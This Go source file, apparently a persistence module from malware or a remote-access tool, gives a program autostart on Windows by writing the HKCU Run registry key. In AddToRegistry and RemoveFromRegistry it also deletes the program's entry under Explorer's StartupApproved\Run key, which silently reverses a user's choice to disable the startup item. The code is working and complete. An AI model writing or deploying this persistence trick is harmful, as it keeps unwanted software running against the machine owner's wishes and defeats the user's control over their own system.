package persistence

import (
	"golang.org/x/sys/windows/registry"
)

const (
	_RUN_ALLOWED string = "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run"
	_AUTO_RUN    string = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
)

func AddToRegistry(filePath string) error {
	key, err := registry.OpenKey(registry.CURRENT_USER, _RUN_ALLOWED, registry.SET_VALUE)
	if err == nil {
		key.DeleteValue(getPersistenceName(_PERSISTENCE_NAME_REG))
		key.Close()
	}

	key, err = registry.OpenKey(registry.CURRENT_USER, _AUTO_RUN, registry.SET_VALUE)
	if err != nil {
		return err
	}

	defer key.Close()

	return key.SetStringValue(
		getPersistenceName(_PERSISTENCE_NAME_REG),
		getPersistenceCommand(_PERSISTENCE_NAME_REG, filePath),
	)
}

func RemoveFromRegistry() error {
	key, err := registry.OpenKey(registry.CURRENT_USER, _RUN_ALLOWED, registry.SET_VALUE)
	if err == nil {
		key.DeleteValue(getPersistenceName(_PERSISTENCE_NAME_REG))
		key.Close()
	}

	key, err = registry.OpenKey(registry.CURRENT_USER, _AUTO_RUN, registry.SET_VALUE)
	if err != nil {
		return err
	}

	defer key.Close()

	return key.DeleteValue(getPersistenceName(_PERSISTENCE_NAME_REG))
}
